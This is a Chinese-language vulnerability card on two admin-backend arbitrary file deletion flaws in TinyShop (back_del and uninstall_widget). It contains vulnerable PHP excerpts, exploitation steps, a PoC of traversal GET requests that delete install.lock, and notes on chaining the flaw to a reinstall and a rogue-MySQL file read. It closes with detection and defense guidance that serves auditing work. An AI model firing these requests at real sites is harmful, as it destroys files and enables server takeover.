---
id: web-php-tinyshop-admin-back-del-uninstall-widget-arbitrary-file-delete
title: TinyShop 后台两处任意文件删除：AdminController back_del 的 back 直拼 `$database_path` 后 unlink，plugin uninstall_widget 的 widget 经 widgetPath 拼 `install.lock` 后 unlink
type: scenario
domain: web
path: web/php
technique: tinyshop-back-del-uninstall-widget-path-traversal-unlink
tags:
- php
- cms
- arbitrary-file-delete
- path-traversal
- unlink
- backend
- install-lock
- tinyshop
- code-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1326
  verified_at: '2026-12-16T16:52:08+08:00'
  notes: 已对照原文与图11-17核对：admin.php back_del 的 back 直拼 database_path 后 unlink（图17 实删 test.txt）、plugin uninstall_widget 经 widgetPath 拼 install.lock 后 unlink、APP_CODE_ROOT 定义均属实；无 CVE/版本；未执行 PoC。
url: /docs/web/php/web-php-tinyshop-admin-back-del-uninstall-widget-arbitrary-file-delete/
draft: false
kb_aliases:
- TinyShop 任意文件删除
- 某shop 任意文件删除
- back_del 路径穿越删除
- uninstall_widget 删除 install.lock
- back 参数 unlink
- widgetPath 路径穿越
---

## 一句话结论

TinyShop（原文脱敏称某 shop V3.1.1，Tiny 框架）后台有两个未过滤的删除入口：`AdminController::back_del()` 把 `Req::args("back")` 直接与 `Tiny::getPath('database')` 拼接后 `unlink()`，`plugin.php::uninstall_widget()` 把 `Req::args("widget")` 传给 `widgetPath()`（拼成 `APP_CODE_ROOT.'widgets/'.strtolower($name).'/'` 并 `is_dir` 校验）再 `unlink($filePath.'install.lock')`；两处都可 `../../` 路径穿越删除服务器上 Web 进程有权限的任意文件（原文用 `back=../../test.txt` 删掉站点根目录 test.txt 验证），典型利用是删 `install.lock` 触发重新安装。

## 原理

- **入口 1：后台备份文件删除 `back_del()`**（`protected/controllers/admin.php`）：
  ```php
  public function back_del()
  {
      $database_path = Tiny::getPath('database');
      $backs = Req::args("back");
      if (!empty($backs)) {
          if (is_array($backs)) {
              foreach ($backs as $back) { unlink($database_path . $back); }
          } else {
              unlink($database_path . $backs);
          }
          $this->redirect("back_list");
      } else { ... }
  }
  ```
  `$backs` 既无 `basename()` 也无 `..` 过滤，直接与数据库备份目录（如 `data/database/`）拼接后 `unlink`，`back=../../test.txt` 即跳出备份目录删除站点根目录文件。
- **入口 2：插件卸载 `uninstall_widget()`**（`protected/controllers/plugin.php`）：
  ```php
  $name = Req::args('widget');
  $filePath = $this->widgetPath($name);
  $fileName = $filePath . 'status.php';
  $file = new File($fileName, 'w+');
  $file->write('<?php return false;');
  $lockFileName = $filePath . 'install.lock';
  unlink($lockFileName);
  ```
  `widgetPath($name)` 的实现：
  ```php
  $filePath = APP_CODE_ROOT . 'widgets/' . strtolower($name) . '/';
  // 若主题下有同名 widgets 目录则改用主题路径 ...
  if (is_dir($filePath)) { return $filePath; }
  return null;
  ```
  `APP_CODE_ROOT = APP_ROOT.'protected/'`。`name` 未过滤：传 `../../install` 时 `$filePath = APP_ROOT/protected/widgets/../../install/` = `APP_ROOT/install/`，`is_dir` 为真通过校验，随后 `unlink(APP_ROOT/install/install.lock)` 删除安装锁，并先写入一个内容固定的 `status.php`（`<?php return false;`）。`strtolower` 要求目标目录名全小写（Linux 上 `install`、`data` 等本身小写，可用）。
- **为什么成立**：两处都是「用户参数 → 字符串拼接 → unlink」，路径前缀只是普通字符串拼接，`../` 未做规范化检查；文件删除权限取决于运行 PHP 的 Web 进程，同用户部署时通常可删站点内任意文件。
- **危害**：删除 `install.lock` 后站点重新进入安装向导（原文截图出现安装页），可重装覆盖数据/配置，或配合安装向导的数据库地址字段指向恶意 MySQL 服务端做 `LOAD DATA LOCAL INFILE` 读取服务器文件；也可删除 `.user.ini`、`.htaccess`、配置/备份文件辅助后续利用。

## 触发条件

- 已登录后台（管理员会话），能访问 `con=admin&act=back_del`、`con=plugin&act=uninstall_widget`（插件控制器名按文件名 plugin 推断）；
- 传入的参数未做 `../` 过滤/规范化；
- Web 进程对目标文件所在目录有写权限（删除文件需要目录可写）；
- 对 `uninstall_widget`：穿越后的目录必须存在（`is_dir` 通过），且目录名路径为小写（`strtolower` 后匹配）。

## 利用步骤

1. 登录后台（原文使用 Burp 抓包里的管理员 PHPSESSID 会话）。
2. 先用自建文件验证 `back_del`：在站点根目录建 `test.txt`，请求 `con=admin&act=back_del&back=../../test.txt`（相对 `data/database/` 上跳两级），`ls` 确认 `test.txt` 被删除（原文截图）。
3. 删安装锁：按实际目录层级调整，如 `back=../../install/install.lock`（具体几层 `../` 取决于 database 目录深度）。
4. 换用 `uninstall_widget`：请求 `con=plugin&act=uninstall_widget&widget=../../install`，`widgetPath` 解析到安装目录后 `unlink(APP_ROOT/install/install.lock)`。
5. 访问站点确认进入安装向导；可继续重装，或把安装向导数据库地址改为攻击者恶意 MySQL 服务端做 LOAD DATA LOCAL INFILE 文件读取。

## PoC

```text
# ① 后台备份删除：back 直拼 $database_path 后 unlink
GET /tinyshop/index.php?con=admin&act=back_del&back=../../test.txt HTTP/1.1
Cookie: PHPSESSID=<管理员会话>
# => unlink(<root>/data/database/../../test.txt) = <root>/test.txt

# ② 插件卸载：widget 经 widgetPath 穿越到 install 目录，再拼 install.lock
GET /tinyshop/index.php?con=plugin&act=uninstall_widget&widget=../../install HTTP/1.1
Cookie: PHPSESSID=<管理员会话>
# => $filePath = APP_ROOT/protected/widgets/../../install/ = APP_ROOT/install/
# => unlink($filePath.'install.lock') = APP_ROOT/install/install.lock
```

## 变体与关联

- 变体：`back` 传数组（`back[]=../../a.txt`）走 `foreach` 批量删除；`widget` 还可指向任意存在的小写目录（删除其中 `install.lock`）。
- 变体：不删安装锁，仅删除日志/备份/`.htaccess` 或备份数据库文件也可造成破坏或辅助下一步。
- 关联：[[web-php-oa-dbbackup-del-choice-traversal]]、[[web-php-jms-backend-file-delete-dir-traversal]]、[[web-generic-file-inclusion-tuzicms-database-delsqlfiles-unlink]]（后台参数拼 unlink 的同类卡）；[[web-generic-auth-cms-reinstall-install-lock-check-patterns]]（删安装锁重装类）。
- 边界：`uninstall_widget` 的 `is_dir` 校验要求穿越后的目录存在且大小写吻合（`strtolower`），否则 `widgetPath` 返回 null，`unlink('install.lock')` 只会在当前工作目录找同名文件；后台未授权不可达。

## 检测与防御

- 检测：审计 `Req::args/Req::get/Req::post` 后直接进 `unlink()` 或拼接路径的代码；后台请求参数出现 `../`、`..%2f`、`%2e%2e`；`install.lock` 消失告警、后台文件删除接口访问日志。
- 防御：删除前用 `basename()` 限定文件名并 `realpath()` 校验最终路径仍在目标目录内（禁止 `..`）；`widgetPath` 对 `$name` 做白名单/字母数字校验；安装锁放到 Web 根之外并设只读；后台强制重新认证并审计删除操作。
